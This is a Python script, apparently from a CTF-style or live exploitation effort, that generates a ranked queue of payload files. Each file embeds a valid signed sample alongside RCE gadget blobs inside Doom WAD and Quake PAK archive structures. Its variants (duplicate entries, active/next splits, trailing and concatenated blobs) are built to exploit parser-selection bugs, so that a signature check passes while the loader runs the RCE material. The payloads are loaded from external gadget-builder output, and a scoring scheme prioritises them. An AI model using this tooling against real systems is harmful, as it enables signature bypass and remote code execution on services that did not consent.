#!/usr/bin/env python3
"""Build a compact queue for Doom WAD / Quake PAK parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-wad-pak-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown WAD/PAK value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    sep = b"\n" if value_mode != "nullsep" else b"\x00"
    return sep.join(field_value(name, value, value_mode) for name, value in fields)


def wad_name(name: str) -> bytes:
    raw = name.upper().encode("ascii", "replace")[:8]
    return raw.ljust(8, b"\x00")


def pak_name(name: str) -> bytes:
    raw = name.encode("utf-8")[:55]
    return raw + b"\x00" * (56 - len(raw))


def wad_blob(entries: list[tuple[str, bytes]], magic: bytes = b"PWAD", trailing: bytes = b"") -> bytes:
    data = bytearray()
    directory = bytearray()
    for name, body in entries:
        offset = 12 + len(data)
        data.extend(body)
        directory.extend(struct.pack("<II8s", offset, len(body), wad_name(name)))
    dir_offset = 12 + len(data)
    return magic + struct.pack("<II", len(entries), dir_offset) + bytes(data) + bytes(directory) + trailing


def pak_blob(entries: list[tuple[str, bytes]], trailing: bytes = b"") -> bytes:
    data = bytearray()
    directory = bytearray()
    for name, body in entries:
        offset = 12 + len(data)
        data.extend(body)
        directory.extend(pak_name(name))
        directory.extend(struct.pack("<II", offset, len(body)))
    dir_offset = 12 + len(data)
    return b"PACK" + struct.pack("<II", dir_offset, len(directory)) + bytes(data) + bytes(directory) + trailing


def map_text(group: list[tuple[str, bytes]], value_mode: str) -> bytes:
    return b"# cucumber map metadata\n" + fields_text(group, value_mode) + b"\n"


def make_game_archive(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    texts = [fields_text(group, value_mode) for group in groups]
    if container_kind == "wad_simple_lumps":
        return wad_blob([(f"SAVE{idx}", text) for idx, text in enumerate(texts)])
    if container_kind == "wad_iwad_lumps":
        return wad_blob([(f"STATE{idx}", text) for idx, text in enumerate(texts)], magic=b"IWAD")
    if container_kind == "wad_duplicate_lumps":
        return wad_blob([("SAVE", text) for text in texts])
    if container_kind == "wad_map_marker":
        entries = [("MAP01", b"")]
        for idx, text in enumerate(texts):
            entries.append((["THINGS", "LINEDEFS", "SIDEDEFS", "SECTORS"][idx % 4], text))
        return wad_blob(entries)
    if container_kind == "wad_current_next":
        names = ["CURRENT", "NEXT", "ACTIVE"]
        return wad_blob([(names[idx % len(names)], text) for idx, text in enumerate(texts)])
    if container_kind == "wad_trailing_blob":
        first = texts[:1] or [b""]
        rest = texts[1:] or texts[:1]
        return wad_blob([("SAVE", first[0])], trailing=b"\n".join(rest))
    if container_kind == "wad_concatenated":
        first = wad_blob([("SAVE", texts[0] if texts else b"")])
        rest = wad_blob([(f"SAVE{idx}", text) for idx, text in enumerate(texts[1:] or texts[:1])])
        return first + rest
    if container_kind == "pak_simple_files":
        return pak_blob([(f"save/save{idx}.bak", text) for idx, text in enumerate(texts)])
    if container_kind == "pak_duplicate_files":
        return pak_blob([("save/state.bak", text) for text in texts])
    if container_kind == "pak_current_next":
        names = ["current/save.bak", "next/save.bak", "active.txt"]
        return pak_blob([(names[idx % len(names)], text) for idx, text in enumerate(texts)])
    if container_kind == "pak_map_cfg":
        entries = [("maps/e1m1.bsp", b"")]
        entries.extend((f"maps/e1m1_{idx}.cfg", map_text(group, value_mode)) for idx, group in enumerate(groups))
        return pak_blob(entries)
    if container_kind == "pak_trailing_blob":
        first = texts[:1] or [b""]
        rest = texts[1:] or texts[:1]
        return pak_blob([("save/state.bak", first[0])], trailing=b"\n".join(rest))
    if container_kind == "pak_concatenated":
        first = pak_blob([("save/state.bak", texts[0] if texts else b"")])
        rest = pak_blob([(f"save/next{idx}.bak", text) for idx, text in enumerate(texts[1:] or texts[:1])])
        return first + rest
    raise ValueError(f"unknown WAD/PAK container kind {container_kind}")


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"wad_duplicate_lumps", "wad_current_next", "pak_duplicate_files", "pak_current_next"}:
        value += 20
    if value_mode in {"lines", "nullsep"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 1200
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, bytes]], pattern: str, fieldset: str, container_kind: str, value_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, make_game_archive(container_kind, groups, value_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = [
        "wad_simple_lumps",
        "wad_iwad_lumps",
        "wad_duplicate_lumps",
        "wad_map_marker",
        "wad_current_next",
        "wad_trailing_blob",
        "wad_concatenated",
        "pak_simple_files",
        "pak_duplicate_files",
        "pak_current_next",
        "pak_map_cfg",
        "pak_trailing_blob",
        "pak_concatenated",
    ]
    value_modes = ["bare", "lines", "nullsep"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for fieldset, payload_key, digest_key in fieldsets:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                add_row(rows, "game_valid_then_rce_entries", fieldset, container_kind, value_mode, [valid_fields, rce_fields])
                add_row(rows, "game_rce_then_valid_entries", fieldset, container_kind, value_mode, [rce_fields, valid_fields])
                add_row(rows, "game_duplicate_fields_valid_then_rce", fieldset, container_kind, value_mode, [[*valid_fields, *rce_fields]])
                add_row(
                    rows,
                    "game_active_next_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest)], [("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                )
                add_row(
                    rows,
                    "game_index_one_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest)], [(payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                )
            add_row(rows, "game_full_inner_valid_then_rce_entries", "inner", container_kind, value_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
            add_row(rows, "game_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
            add_row(rows, "game_full_inner_active_next", "inner", container_kind, value_mode, [[("CurrentInner", valid_inner)], [("NextInner", rce_inner), ("Active", b"next")]])
            add_row(rows, "game_full_inner_index_one", "inner", container_kind, value_mode, [[("Inner0", valid_inner)], [("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_wad_pak_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_wad_pak",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in Doom WAD / Quake PAK directory structures to target game-archive parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_wad_pak_rank"] = idx
        rec["inner_wad_pak_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
